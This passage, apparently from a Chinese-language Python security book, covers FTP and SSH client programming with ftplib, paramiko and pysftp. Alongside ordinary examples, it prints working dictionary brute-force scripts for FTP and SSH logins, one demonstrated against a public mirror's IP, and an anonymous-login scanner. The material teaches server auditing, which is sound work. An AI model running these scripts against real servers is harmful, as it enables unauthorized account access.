from ftplib import FTP
def writeData(data):
    file_descryptor.write(data+"\n")
ftp_client=FTP('ftp.be.debian.org')
ftp_client.login()
ftp_client.cwd('/www.kernel.org/pub/linux/kernel/v6.x/')
file_descryptor=open('ChangeLog-6.0', 'wt')
ftp_client.retrlines('RETR ChangeLog-6.0', writeData)
file_descryptor.close()
ftp_client.quit()
```

在前面的代码中，我们连接到`ftp.be.debian.org`的FTP服务器，使用`cwd()`方法切换到目录`/www.kernel.org/pub/linux/kernel/v6.x/`，并下载该服务器上的特定文件。为了下载文件，我们使用`retrlines()`方法。我们需要将`RETR`命令与文件名作为输入参数传递，并传递一个名为`writeData()`的回调函数，该函数将在每次接收到数据块时执行。

与我们之前实现的方式类似，在下面的示例中，我们使用`ftp_client`实例的`ntransfercmd()`方法来应用`RETR`命令，以字节数组的形式接收文件数据。你可以在GitHub仓库`ftplib`文件夹中的`ftp_download_file_bytes.py`文件中找到以下代码：

```python
from ftplib import FTP
ftp_client=FTP('ftp.be.debian.org')
ftp_client.login()
ftp_client.cwd('/www.kernel.org/pub/linux/kernel/v6.x/')
ftp_client.voidcmd("TYPE I")
datasock,estsize=ftp_client.ntransfercmd("RETR ChangeLog-6.0")
transbytes=0
with open('ChangeLog-6.0','wb') as file_descryptor:
    while True:
        buffer=datasock.recv(2048)
        if not len(buffer):
            break
        file_descryptor.write(buffer)
        transbytes +=len(buffer)
        print("Bytes received",transbytes,"Total",(estsize,100.0*float(transbytes)/float(estsize)),str('%'))
datasock.close()
ftp_client.quit()
```

在前面的代码中，我们执行`RETR`命令来下载文件，使用一个循环来控制`buffer`变量中接收到的数据。

执行前面的脚本会给我们以下输出：

```
$ python ftp_download_file_bytes.py
Bytes received 1400 Total (14871435, 0.009414020906523143) %
Bytes received 2800 Total (14871435, 0.018828041813046287) %
Bytes received 4848 Total (14871435, 0.03259940953916014) %
Bytes received 6896 Total (14871435, 0.046370777265274) %
...
Bytes received 14870048 Total (14871435, 99.99067339500189) %
Bytes received 14871435 Total (14871435, 100.0) %
```

正如你所看到的，我们有多种方式下载文件。在`ftp_download_file.py`脚本中，我们使用`retrbinary()`方法下载文件，而在前面的脚本中，我们使用套接字和字节，需要更底层的知识。接下来，让我们了解`ftplib`模块提供的其他一些函数。

## 其他ftplib函数

ftplib提供了其他可用于执行FTP操作的函数，其中一些如下：

- `FTP.getwelcome()`：获取欢迎消息
- `FTP.pwd()`：返回当前目录
- `FTP.cwd(path)`：更改工作目录
- `FTP.dir(path)`：返回目录列表
- `FTP.nlst(path)`：返回目录中文件名的列表
- `FTP.size(file)`：返回作为参数传递的文件的大小

让我们重点关注`FTP.dir(path)`和`FTP.nlst(path)`方法。在下面的示例中，我们将使用`dir()`和`nlst()`方法列出Linux内核FTP服务器上可用的文件。你可以在GitHub仓库`ftplib`文件夹中的`ftp_listing_files.py`文件中找到以下代码：

```python
from ftplib import FTP
ftp_client=FTP('ftp.be.debian.org')
print("Server: ",ftp_client.getwelcome())
print(ftp_client.login())
print("Files and directories in the root directory:")
ftp_client.dir()
ftp_client.cwd('/www.kernel.org/pub/linux/kernel/v6.x/')
files=ftp_client.nlst()
files.sort()
print("%d files in /pub/linux/kernel directory:"%len(files))
for file in files:
    print(file)
ftp_client.quit()
```

在前面的代码中，我们使用`getwelcome()`方法获取有关FTP版本的信息。使用`dir()`方法，我们列出根目录中的文件和目录，使用`nlst()`方法，我们列出Linux内核中可用的版本。

执行前面的脚本会给我们以下输出：

```
$ python ftp_listing_files.py
Server: 220 ProFTPD Server (mirror.as35701.net) [::ffff:195.234.45.114]
230-Welcome to mirror.as35701.net.
230-The server is located in Brussels, Belgium.
230-Server connected with gigabit ethernet to the internet.
230-The server maintains software archive accessible via ftp, http, https
and rsync.
230-ftp.be.debian.org is an alias for this host, but https will not work
with that
230-alias. If you want to use https use mirror.as35701.net.
230-Contact: kurt@roeckx.be
230 Anonymous access granted, restrictions apply
Files and directories in the root directory:
lrwxrwxrwx 1 ftp ftp 16 May 14 2011 backports.org -> /
backports.org/debian-backports
drwxr-xr-x 9 ftp ftp 4096 Jul 7 14:40 debian
...
113 files in /pub/linux/kernel directory:
...
```

我们可以看到如何获取FTP服务器版本、根目录中可用的文件列表以及`/pub/linux/kernel`路径中可用的文件数量。这些信息在审计和测试服务器时可能非常有用。

## 使用ftplib暴力破解FTP用户凭证

`ftplib`模块也可用于创建脚本，以自动化某些任务或对FTP服务器执行字典攻击。术语“字典攻击”指的是一种黑客技术，允许你测试受用户名和密码保护的系统和应用程序的安全性。

我们可以实现的主要用例之一是检查FTP服务器是否容易受到使用字典的暴力攻击。例如，使用以下脚本，我们可以使用用户和密码字典对FTP服务器执行攻击。你可以在GitHub仓库`ftplib`文件夹内的`ftp brute force directory`文件夹中的`ftp_brute_force_multiprocessing.py`文件中找到以下代码：

```python
import ftplib
import multiprocessing
```

def brute_force(ip_address, user, password):
    ftp = ftplib.FTP(ip_address)
    try:
        print("Testing user {}, password {}".format(user, password))
        response = ftp.login(user, password)
        if "230" in response and "access granted" in response:
            print("[*]Successful brute force")
            print("User: " + user + " Password: " + password)
        else:
            pass
    except Exception as exception:
        print('Connection error', exception)

def main():
    ip_address = input("Enter IP address or host name:")
    with open('users.txt', 'r') as users:
        users = users.readlines()
    with open('passwords.txt', 'r') as passwords:
        passwords = passwords.readlines()
    for user in users:
        for password in passwords:
            process = multiprocessing.Process(target=brute_force,
            args=(ip_address, user.rstrip(), password.rstrip(),))
            process.start()

if __name__ == '__main__':
    main()

在前面的代码中，我们使用了`multiprocessing`模块，通过为每个用户名/密码组合创建一个进程实例来执行`brute_force()`方法。这里我们使用`brute_force()`函数来检查我们从两个名为`users.txt`和`passwords.txt`的文本文件中读取的每个用户名和密码组合。在下面的输出中，我们可以看到前面脚本的执行情况。我们可以使用之前测试过的FTP域名`ftp.be.debian.org`的IP地址来测试它。请记住，在我们无法控制的IP地址上运行此脚本可能会带来额外的风险：

```
$ python ftp_brute_force_multiprocessing.py
Enter IP address or host name:195.234.45.114
Testing user user1, password password1
Connection error 530 Login incorrect.
Testing user user1, password password2
Connection error 530 Login incorrect.
Testing user user1, password anonymous
Connection error 530 Login incorrect.
Testing user user2, password password1
Connection error 530 Login incorrect.
Testing user user2, password password2
Connection error 530 Login incorrect.
Testing user user2, password anonymous
Connection error 530 Login incorrect.
Testing user anonymous, password password1
[*]Successful brute force
User: anonymous Password: anonymous
```

在前面的输出中，我们可以看到我们如何测试所有可能的用户名和密码组合，直到找到正确的组合。如果我们尝试连接时获得响应代码`230`和字符串`"access granted"`，我们就知道这个组合是正确的。

因此，通过使用这种字典方法，我们可以查明我们的FTP服务器是否容易受到暴力破解攻击，从而在发现任何漏洞时加强安全性。现在让我们进入下一节，我们将使用Python构建一个匿名FTP扫描器。

## 使用Python构建匿名FTP扫描器

我们可以使用`ftplib`模块来构建一个脚本，以确定服务器是否提供匿名登录。此机制包括向FTP服务器提供单词**anonymous**作为用户的名称和密码。通过这种方式，我们可以在不知道特定用户数据的情况下向FTP服务器发送查询。你可以在GitHub仓库中`ftplib`文件夹下的`checkFTPanonymousLogin.py`文件中找到以下代码：

```python
import ftplib

def anonymousLogin(hostname):
    try:
        ftp = ftplib.FTP(hostname)
        response = ftp.login('anonymous', 'anonymous')
        print(response)
        if "230 Anonymous access granted" in response:
            print('\n[*] ' + str(hostname) + ' FTP Anonymous Login Succeeded.')
            print(ftp.getwelcome())
            ftp.dir()
    except Exception as exception:
        print(str(exception))
        print('\n[-] ' + str(hostname) + ' FTP Anonymous Login Failed.')

hostname = 'ftp.be.debian.org'
anonymousLogin(hostname)
```

在前面的代码中，`anonymousLogin()`函数接受一个主机名作为参数，并使用匿名用户检查与FTP服务器的连接。该函数尝试使用匿名凭据创建FTP连接，并显示与服务器相关的信息以及根目录中的文件列表。

类似地，我们可以实现一个函数，仅使用`FTP`类构造函数和上下文管理器方法来检查匿名用户登录。你可以在GitHub仓库中`ftplib`文件夹下的`ftp_list_server_anonymous.py`文件中找到以下代码：

```python
import ftplib

FTP_SERVER_URL = 'ftp.be.debian.org'
DOWNLOAD_DIR_PATH = '/www.kernel.org/pub/linux/kernel/v6.x/'

def check_anonymous_connection(host, path):
    with ftplib.FTP(host, user="anonymous") as connection:
        print("Welcome to ftp server ", connection.getwelcome())
        for name, details in connection.mlsd(path):
            print(name, details['type'], details.get('size'))

if __name__ == '__main__':
    check_anonymous_connection(FTP_SERVER_URL, DOWNLOAD_DIR_PATH)
```

这里，我们使用在`FTP_SERVER_URL`和`DOWNLOAD_DIR_PATH`中定义的常量来测试与该服务器的匿名连接。如果连接成功，我们将获得欢迎消息和位于此路径的文件。以下可能是执行前面脚本的部分输出：

```
$ python ftp_list_server_anonymous.py
Welcome to ftp server  220 ProFTPD Server (mirror.as35701.net)
[::ffff:195.234.45.114]
linux-6.0.13.tar.sign file 989
linux-6.0.9.tar.xz file 133911648
linux-6.0.7.tar.gz file 214112261
linux-6.0.8.tar.sign file 987
...
```

我们可以使用匿名访问来获取有关FTP服务器上可访问目录和页面的信息。在下面的示例中，我们使用匿名用户访问FTP服务器，获取目录列表，并获取默认页面。你可以在GitHub仓库中`ftplib`文件夹下的`ftp_anonymous_directory_list.py`文件中找到以下代码：

```python
import ftplib

def return_default(ftp):
    try:
        dir_list = ftp.nlst()
        print(dir_list)
    except Exception as e:
        print(f'[-] Could not list directory contents.\n'
              f'[-] Skipping To Next Target.\n'
              f'[-] Exception: {e}')
        return
    ret_list = []
    for file in dir_list:
        fn = file.lower()
        if '.php' in fn or '.htm' in fn or '.asp' in fn:
            print(f'[+] Found default page: {file}')
        ret_list.append(file)
    return ret_list

if __name__ == "__main__":
    tgt_host = 'ftp.be.debian.org'
    username = 'anonymous'
    password = 'anonymous'
    ftp_conn = ftplib.FTP(tgt_host)
    ftp_conn.login(username, password)
```

执行前面的脚本会给我们以下输出：

```
$ python ftp_anonymous_directory_list.py
['ubuntu-cloudimages', 'debian', 'mint-iso', 'debian-cd', 'ubuntu',
'welcome.msg', 'debian-security', 'mint', 'video.fosdem.org', 'ubuntu-
releases', 'www.kernel.org', 'ubuntu-ports', 'ftp.irc.org', 'ubuntu-
cdimage', 'HEADER.html']
[+] Found default page: HEADER.html
```

在本节中，我们回顾了Python标准库的`ftplib`模块，它为我们提供了快速轻松地创建FTP客户端的必要方法。

现在你已经了解了从FTP服务器传输文件和获取信息的基础知识，让我们继续学习如何使用`paramiko`模块连接到SSH服务器。

## 使用paramiko和pysftp连接SSH服务器

在本节中，我们将回顾SSH协议和`paramiko`模块，它们为我们提供了以简单方式创建SSH客户端的必要方法。

SSH协议是当今使用最广泛的协议之一，因为它使用对称和非对称加密来为传输的数据提供机密性、身份验证和完整性。由于加密以及公钥和私钥的使用，客户端和服务器之间的通信安全性得到了增强。SSH已成为在两台计算机之间执行安全数据通信的非常流行的网络协议。通信双方都使用SSH密钥对来加密他们的通信。

每个密钥对都有一个私钥和一个公钥。公钥可以发布给任何可能感兴趣的人，而私钥则始终保密并安全地保存，除了密钥所有者之外，任何人都无法访问。公钥和私钥可以由**认证机构（CA）**生成并进行数字签名。这些密钥也可以使用`ssh-keygen`等工具从命令行生成。当SSH客户端连接到服务器时，它会将服务器的公钥注册到一个特殊文件中，该文件以隐藏方式存储，称为`/.ssh/known_hosts`文件。

## 在Debian Linux上执行SSH服务器

如果你运行的是基于Debian Linux的发行版，你可以使用以下命令安装`openssh`软件包：

```
$ apt-get install openssh-server
```

使用以下命令，我们可以启动并检查SSH服务器状态：

```
$ sudo systemctl start ssh
$ sudo systemctl status ssh
```

sshd.service - OpenSSH 守护进程
     已加载：已加载（/usr/lib/systemd/system/sshd.service；已禁用；供应商预设：已禁用）
     活动：自 2023-01-05 23:12:06 CET 起处于活动（运行）状态；已运行 20 小时
   主进程 ID：65319 (sshd)
      任务数：1（限制：9349）
     内存：2.0M
        CPU：75ms
     CGroup：/system.slice/sshd.service
             └─65319 "sshd: /usr/bin/sshd -D [listener] 0 of 10-100 startups"
de gen. 05 23:12:06 linux-hpelitebook8470p systemd[1]: 已启动 OpenSSH 守护进程。
de gen. 05 23:12:06 linux-hpelitebook8470p sshd[65319]: 服务器正在监听 0.0.0.0 端口 22。
de gen. 05 23:12:06 linux-hpelitebook8470p sshd[65319]: 服务器正在监听 :: 端口 22。

在之前的输出中，我们可以看到 SSH 服务器已在本地主机的 22 端口上启动。既然我们的 SSH 服务器已经启动，让我们来了解一下 paramiko 模块，它将为我们提供必要的方法，以便轻松创建 SSH 客户端。

> 如果我们使用的是其他 Linux 发行版，我们可以参考仓库中找到的说明：https://github.com/openssh/openssh-portable。

如果我们使用的是 Windows 系统，可以使用以下仓库来下载和安装二进制文件：https://github.com/PowerShell/Win32-OpenSSH/releases。

## 介绍 paramiko 模块

**paramiko** 是一个用 Python 编写的模块，支持 SSHV1 和 SSHV2 协议，允许创建客户端并连接到 SSH 服务器。由于 SSH1 不安全，由于已发现不同的漏洞，不建议使用它。如今，SSH2 是推荐的版本，因为它支持新的加密算法。

该模块依赖于 pycrypto 和 cryptography 库进行所有加密操作，并允许创建本地、远程和动态加密隧道。

在 paramiko 模块的主要优势中，我们可以强调以下几点：

-   它以一种对任何开发者来说都舒适且易于理解的方式，封装了针对 SSH 服务器执行自动化脚本所涉及的复杂性。
-   它通过 pycrypto 和 cryptography 模块支持 SSH2 协议，以实现与公钥和私钥加密相关的细节。
-   它允许通过公钥认证、密码认证以及创建 SSH 隧道。
-   它允许我们编写功能与其他 SSH 客户端（如 PuTTY 或 OpenSSH 客户端）相同的健壮 SSH 客户端。
-   它支持使用 SFTP 协议安全地传输文件。

你可以使用以下命令直接从 pip Python 仓库安装 paramiko：

```
$ pip3 install paramiko
```

你可以在 Python 3.4+ 版本中安装它，并且你的系统上必须安装一些依赖项，例如 pycrypto 和 cryptography 模块，具体取决于你要安装的版本。这些库为 SSH 协议提供基于 C 的底层加密算法。cryptography 模块的安装详情可以在 https://cryptography.io/en/latest/installation 找到。

## 使用 paramiko 建立 SSH 连接

我们可以使用 paramiko 模块创建一个 SSH 客户端，然后将其连接到 SSH 服务器。该模块提供了 SSHClient() 类，它代表一个以安全方式发起服务器连接的接口。这些指令将创建一个新的 SSHClient 实例，并通过调用 connect() 方法，使用用户名和密码凭据作为参数连接到 SSH 服务器：

```
>>> import paramiko
>>> ssh_client = paramiko.SSHClient()
>>> ssh_client.connect('host', username='username', password='password')
```

默认情况下，此客户端类的 SSHClient 实例将拒绝连接到其密钥未保存在你的 known_hosts 文件中的主机。使用 AutoAddPolicy() 类，你可以设置一个接受未知主机密钥的策略。为此，你需要在 ssh_client 对象上执行 set_missing_host_key_policy() 方法并传递以下参数。

将 AutoAddPolicy() 的一个实例传递给此方法，为你提供了一种信任所有密钥策略的方式：

```
>>> ssh_client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
```

通过前面的指令，paramiko 会自动将远程服务器指纹添加到操作系统的主机文件中。现在，由于我们正在执行自动化，我们将通知 paramiko 在第一次接受这些密钥，而不会中断会话或提示用户输入。如果你需要将接受的连接限制为仅特定主机，那么你可以使用 load_system_host_keys() 方法来添加系统主机密钥和系统指纹：

```
>>> ssh_client.load_system_host_keys()
```

你可以在 GitHub 仓库中 paramiko 文件夹下的 paramiko_test.py 文件中找到以下代码：

```
import paramiko
import socket
#put data about your ssh server
host = 'localhost'
username = 'username'
password = 'password'
try:
    ssh_client = paramiko.SSHClient()
    paramiko.common.logging.basicConfig(level=paramiko.common.DEBUG)
    #The following lines add the server key automatically to the know_hosts file
    ssh_client.load_system_host_keys()
    ssh_client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    response = ssh_client.connect(host, port = 22, username = username, password = password)
    print('connected with host on port 22',response)
    transport = ssh_client.get_transport()
    security_options = transport.get_security_options()
    print(security_options.kex)
    print(security_options.ciphers)
```

在前面的脚本中，我们正在测试与 host 变量中定义的 localhost 服务器的连接。然而，这还不是结束。

在下面的代码中，我们处理与 SSH 服务器连接相关的 paramiko 异常以及与服务器的 socket 连接相关的其他异常：

```
except paramiko.BadAuthenticationType as exception:
    print("BadAuthenticationException:",exception)
except paramiko.SSHException as sshException:
    print("SSHException:",sshException)
except socket.error as socketError:
    print("socketError:",socketError)
finally:
    print("closing connection")
    ssh_client.close()
```

如果发生连接错误，将根据主机不存在或凭据不正确抛出适当的异常。在下面的输出中，我们可以看到我们用于连接 SSH 服务器的 OpenSSH 版本以及服务器支持的加密算法信息：

```
$ python paramiko_test.py
DEBUG:paramiko.transport:starting thread (client mode): 0xb6edfee0
DEBUG:paramiko.transport:Local version/idstring: SSH-2.0-paramiko_2.8.0
DEBUG:paramiko.transport:Remote version/idstring: SSH-2.0-OpenSSH_9.0
INFO:paramiko.transport:Connected (version 2.0, client OpenSSH_9.0)
DEBUG:paramiko.transport:kex algos:['sntrup761x25519-sha512@openssh.com', 'curve25519-sha256', 'curve25519-sha256@libssh.org', 'ecdh-sha2-nistp256', 'ecdh-sha2-nistp384', 'ecdh-sha2-nistp521', 'diffie-hellman-group-exchange-sha256', 'diffie-hellman-group16-sha512', 'diffie-hellman-group18-sha512', 'diffie-hellman-group14-sha256'] server key:['rsa-sha2-512', 'rsa-sha2-256', 'ecdsa-sha2-nistp256', 'ssh-ed25519'] client encrypt:['chacha20-poly1305@openssh.com', 'aes128-ctr', 'aes192-ctr', 'aes256-ctr', 'aes128-gcm@openssh.com', 'aes256-gcm@openssh.com'] server encrypt:['chacha20-poly1305@openssh.com', 'aes128-ctr', 'aes192-ctr', 'aes256-ctr', 'aes128-gcm@openssh.com', 'aes256-gcm@openssh.com'] client mac:['umac-64-etm@openssh.com', 'umac-128-etm@openssh.com', 'hmac-sha2-256-etm@openssh.com', 'hmac-sha2-512-etm@openssh.com', 'hmac-sha1-etm@openssh.com', 'umac-64@openssh.com', 'umac-128@openssh.com', 'hmac-sha2-256', 'hmac-sha2-512', 'hmac-sha1'] server mac:['umac-64-etm@openssh.com', 'umac-128-etm@openssh.com', 'hmac-sha2-256-etm@openssh.com', 'hmac-sha2-512-etm@openssh.com', 'hmac-sha1-etm@openssh.com', 'umac-64@openssh.com', 'umac-128@openssh.com', 'hmac-sha2-256', 'hmac-sha2-512',
```

## 使用 AutoAddPolicy

Paramiko 需要验证与我们正在建立 SSH 连接的机器之间的信任关系。此验证通过 `set_missing_host_key_policy()` 方法完成。默认情况下，`paramiko.SSHClient` 对象将策略设置为 `RejectPolicy`。然而，使用此方法，我们可以将策略设置为 `TrustAll`。为 `set_missing_host_key_policy()` 解析一个 `AutoAddPolicy` 实例会将其更改为允许任何主机：

```python
>>> import paramiko
>>> data = dict(hostname=HOST, port=PORT, username=USER,
                password=PASSWORD)
>>> ssh_client = paramiko.SSHClient()
>>> ssh_client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
>>> ssh_client.connect(**data)
```

如果连接成功，它将显示与 SSH 服务器和支持的加密算法相关的信息。

> 需要牢记的最重要一点之一是，在客户端计算机上建立用于定位主机密钥的默认策略。否则，如果找不到主机密钥（通常位于 `/.ssh/known_hosts` 文件中），Python 将抛出以下 paramiko 异常：`raise SSHException('Unknown server %s' % hostname) paramiko.SSHException: Unknown server`。

paramiko 允许通过密码和密钥对两种方式验证用户，这使其成为服务器策略之外进行用户身份验证的理想选择。当您首次连接到 SSH 服务器时，如果 SSH 服务器密钥未存储在客户端，您将收到一条警告消息，说明服务器密钥未缓存在系统中，并会提示您是否要接受这些密钥。

正如我们可以连接到 SSH 服务器并在拥有适当权限的情况下在服务器上执行任何命令一样，我们也可以实现诸如以安全方式下载文件之类的功能。

在下面的示例中，`SFTP_Connection` 类包含 `__init__` 方法，该方法允许我们使用默认值初始化主机名或 IP 地址、用户名和密码属性，以及 `connect()` 方法，该方法用于连接到服务器。您可以在 GitHub 仓库 paramiko 文件夹中的 `SFTP_paramiko.py` 文件中找到以下代码：

```python
import paramiko
import getpass

class SFTP_Connection:
    def __init__(self):
        self.HOST = 'localhost'
        self.USERNAME = 'linux'
        self.PASSWORD = ''

    def connect(self):
        try:
            self.PASSWORD = getpass.getpass()
        except Exception as exception:
            print('Exception:', exception)
        client = paramiko.SSHClient()
        client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        client.load_system_host_keys()
        client.connect(hostname=self.HOST, username=self.USERNAME,
                       password=self.PASSWORD)
        sftp = client.open_sftp()
        print(sftp)
        dirlist = sftp.listdir('.')
        print("Directory list:", dirlist)
        sftp.chdir('/etc/')
        sftp.get('hosts', 'my_hosts_file')
        sftp.close()
        client.close()

if __name__ == '__main__':
    ssh = SFTP_Connection()
    ssh.connect()
```

在前面的代码中，我们创建了一个 `paramiko.SSHClient()` 句柄来进行连接，我们将其分配给 `client` 变量，然后我们将 `client.open_sftp()` 句柄分配给 `sftp` 变量以管理 sftp 连接。使用 `listdir()` 方法，我们获取目录列表，使用 `chdir()` 方法，我们更改服务器目录。此时，需要提及的是，您需要根据您的操作系统修改 `__init__()` 方法中的用户名和密码设置：

```
$ python SFTP_paramiko.py
Password:
<paramiko.sftp_client.SFTPClient object at 0x7fb08c4b9be0>
Directory list: ['.cache', '.maltego', '.scala_history', '.gnupg',
'index.html.1', 'wekafiles', '.condarc', '.bashrc', 'Documents',
'.recently-used', '.kivy', '.afirma', 'Escritorio', '.google-cookie',
'.continuum', '.mongorc.js', '.snap', '.dvdcss', '.aura_cache',
'Videos', '.bash_history', '.wget-hsts', 'print.pdf', '.conda', 'cache_
pretrained', '.mono', '.java', '.dir_colors', '.hplip', 'metasploitable',
'.config', 'index.html', '.javacpp', '.ipython', 'anaconda3', 'nltk_
data', '.vagrant.d', '.ssr', '.docker', 'PycharmProjects', '.ssh',
'.bash_profile', '.zhistory', 'Música', '.BurpSuite', '.zshrc',
'.lesshst', '.gitconfig', '.astropy', 'Documentos', '.bash_logout',
'go', '.zcompdump', 'sshkeys.txt', '.pdfbox.cache', '.scapy_history',
'.zsh', '.Xclients', '.psql_history', '.anaconda', '.zoom', '.poetry',
'.postgresql', '.pki', '.xinitrc', '.mozilla', '.aws', '.thumbnails',
'Imágenes', '.mongodb', '.pyenv', '.jupyter', 'keys.txt', '.zenmap',
'.var', 'Público', 'cockroach-v21.2.9.linux-amd64', '.ivy2',
'.cockroachsql_history', 'Descargas', 'Plantillas', 'demo', '.designer',
'.local', 'mongodb_data', '.dbshell', 'VirtualBox VMs', '.m2', '.vaex',
'.mysql_history', '.spiderfoot']
```

执行前面的脚本时，我们列出当前目录中的文件，下载位于 `/etc/` 文件夹中的 hosts 文件，并将其保存在我们的计算机上，命名为 `my_hosts_file`。

## 使用 paramiko 运行命令

现在我们已经使用 paramiko 连接到远程主机，我们可以使用此连接在远程主机上执行命令。要在目标主机上运行任何命令，我们需要调用 `exec_command()` 方法，并将命令作为其参数传递：

```python
>>> ssh_client.connect(hostname, port, username, password)
>>> stdin, stdout, stderr = ssh_client.exec_command(cmd)
>>> for line in stdout.readlines():
>>>     print(line.strip())
>>> ssh_client.close()
```

以下示例展示了如何建立与目标主机的 SSH 连接，然后运行用户输入的命令。为了执行该命令，我们使用了从登录服务器时打开的会话中获得的 `ssh_session` 对象的 `exec_command()` 方法。您可以在 GitHub 仓库 paramiko 文件夹中的 `ssh_execute_command.py` 文件中找到以下代码：

```python
import getpass
import paramiko

HOSTNAME = 'localhost'
PORT = 22

def run_ssh_cmd(username, password, command, hostname=HOSTNAME, port=PORT):
    ssh_client = paramiko.SSHClient()
    ssh_client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    ssh_client.load_system_host_keys()
    ssh_client.connect(hostname, port, username, password)
    stdin, stdout, stderr = ssh_client.exec_command(command)
    #print(stdout.read())
    stdin.close()
    for line in stdout.read().splitlines():
        print(line.decode())

if __name__ == '__main__':
    hostname = input("Enter the target hostname: ")
    port = input("Enter the target port: ")
    username = input("Enter username: ")
    password = getpass.getpass(prompt="Enter password: ")
    command = input("Enter command: ")
    run_ssh_cmd(username, password, command)
```

在前面的脚本中，我们创建了一个名为 `run_ssh_cmd()` 的函数，该函数连接到 SSH 服务器并运行用户输入的命令。

连接到 SSH 服务器的另一种方式是通过 `Transport()` 方法，该方法接受要连接的 IP 地址作为参数，并提供另一种类型的对象来对服务器进行身份验证。在下面的示例中，我们执行与前面脚本相同的功能，但在此情况下，我们使用 `Transport` 类与 SSH 服务器建立连接。您可以在 GitHub 仓库 paramiko 文件夹中的 `SSH_command_transport.py` 文件中找到以下代码：

```python
import paramiko
import getpass

def run_ssh_command(hostname, user, passwd, command):
    transport = paramiko.Transport(hostname)
    try:
        transport.start_client()
    except Exception as exception:
        print(exception)
    try:
        transport.auth_password(username=user, password=passwd)
    except Exception as exception:
        print(exception)
    if transport.is_authenticated():
        print(transport.getpeername())
        channel = transport.open_session()
        channel.exec_command(command)
        response = channel.recv(1024)
        print('Command %r(%r)-->%s' % (command, user, response))

if __name__ == '__main__':
    hostname = input("Enter the target hostname: ")
    port = input("Enter the target port: ")
    username = input("Enter username: ")
    password = getpass.getpass(prompt="Enter password: ")
    command = input("Enter command: ")
    run_ssh_command(hostname, username, password, command)
```

在之前的代码中，`start_client()` 方法允许我们打开一个新会话来执行命令，而 `auth_password()` 方法用于验证用户名和密码。

执行之前的脚本时，我们可以在服务器上看到认证信息以及执行 `whoami` 命令的结果，该命令返回已认证的用户：

```
$ python SSH_command_transport.py
Enter the target hostname: localhost
Enter the target port: 22
Enter username: linux
Enter password:
Enter command: whoami
('::1', 22, 0, 0)
Command 'whoami'('linux')-->b'linux\n'
```

## 使用 paramiko 暴力破解 SSH 用户凭证

正如我们实现了用于检查 FTP 服务器凭证的脚本一样，我们也可以实现另一个脚本，用于检查 SSH 服务器是否容易受到使用字典的暴力破解攻击。

我们可以实现一个方法，该方法接受两个文件作为输入（`users.txt` 和 `passwords.txt`），并通过暴力破解过程尝试测试所有可能的用户名和密码组合。当尝试一组用户名和密码组合时，如果能够建立连接，你还可以在 SSH 服务器上执行命令。

请注意，如果我们遇到连接错误，我们有一个异常块，可以根据连接失败的原因执行不同的错误管理任务，无论是由于认证错误（`paramiko.AuthenticationException`）还是与服务器的连接错误（`socket.error`）。

与用户名和密码相关的文件是简单的明文文件，包含数据库和操作系统的常见默认用户名和密码。这些文件的示例可以在 fuzzdb 项目中找到：https://github.com/fuzzdb-project/fuzzdb/tree/master/wordlists-user-passwd。使用以下脚本，我们可以使用用户和密码字典对 SSH 服务器执行攻击。你可以在 `ssh_brute_force.py` 文件中找到以下代码：

```python
import paramiko
import socket
import time

def brute_force_ssh(hostname, port, user, password):
    log = paramiko.util.log_to_file('log.log')
    ssh_client = paramiko.SSHClient()
    ssh_client.load_system_host_keys()
    ssh_client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    try:
        print('Testing credentials {}:{}'.format(user, password))
        ssh_client.connect(hostname, port=port, username=user, password=password, timeout=5)
        print('credentials ok {}:{}'.format(user, password))
    except paramiko.AuthenticationException as exception:
        print('AuthenticationException:', exception)
    except socket.error as error:
        print('SocketError:', error)

def main():
    hostname = input("Enter the target hostname: ")
    port = input("Enter the target port: ")
    users = open('users.txt', 'r').readlines()
    passwords = open('passwords.txt', 'r').readlines()
    for user in users:
        for password in passwords:
            time.sleep(3)
            brute_force_ssh(hostname, port, user.rstrip(), password.rstrip())

if __name__ == '__main__':
    main()
```

在之前的代码中，我们实现了一个名为 `brute_force_ssh()` 的方法，该方法尝试为每个用户-密码组合与 SSH 服务器建立连接。此外，在此方法中，我们使用 `paramiko.util.log_to_file('paramiko.log')` 指令来保存 paramiko 在执行脚本时记录的所有活动。

在之前的代码中，我们实现了一个暴力破解过程，其中我们调用 `brute_force_ssh()` 方法并遍历用户和密码的组合。执行之前的脚本时，我们可以看到它如何测试不同的用户名和密码组合，直到尝试完文件中的所有组合或找到正确的凭证：

```
$ python ssh_brute_force.py
Enter the target hostname: localhost
Enter the target port: 22
Testing credentials user1:password1
AuthenticationException: Authentication failed.
Testing credentials user1:LINUX
AuthenticationException: Authentication failed.
Testing credentials linux:password1
AuthenticationException: Authentication failed.
Testing credentials linux:LINUX
credentials ok linux:LINUX
```

接下来，我们将使用 `pysftp` 模块（基于 paramiko）连接到 SSH 服务器。

## 使用 pysftp 建立 SSH 连接

`pysftp` 是 paramiko 的一个封装，支持远程 SSH 交互和文件传输。有关此包的更多详细信息，请参阅 PyPI 仓库：https://pypi.org/project/pysftp。要在你的环境中使用 pip 安装 pysftp，请运行以下命令：

```
$ python3 -m pip install pysftp
```

在以下示例中，我们正在列出特定目录中的文件。你可以在 `pysftp` 文件夹内的 `testing_pysftp.py` 文件中找到以下代码：

```python
import pysftp
import getpass

HOSTNAME = 'localhost'
PORT = 22

def sftp_getfiles(username, password, hostname=HOSTNAME, port=PORT):
    cnopts = pysftp.CnOpts(knownhosts='known_hosts')
    # Load the public SSH key into the known hosts file
    cnopts.hostkeys.load('/home/linux/.ssh/known_hosts')
    with pysftp.Connection(host=hostname, username=username,
        password=password, cnopts=cnopts) as sftp:
        print("Connection successfully established with server... ")
        sftp.cwd('/')
        list_directory = sftp.listdir_attr()
        for directory in list_directory:
            print(directory.filename, directory)

if __name__ == '__main__':
    hostname = input("Enter the target hostname: ")
    port = input("Enter the target port: ")
    username = input("Enter your username: ")
    password = getpass.getpass(prompt="Enter your password: ")
    sftp_getfiles(username, password, hostname, port)
```

在之前的脚本中，我们使用 `listdir_attr()` 方法列出目录的内容。与服务器建立连接后，我们使用 `cwd()` 方法更改为根目录，将目录路径作为第一个参数提供。使用 `with` 指令，连接在块结束时自动关闭，我们不需要手动关闭与服务器的连接。这可能是之前脚本的输出：

```
$ python testing_pysftp.py
Enter the target hostname: localhost
Enter the target port: 22
Enter your username: linux
Enter your password:
Connection successfully established with server...
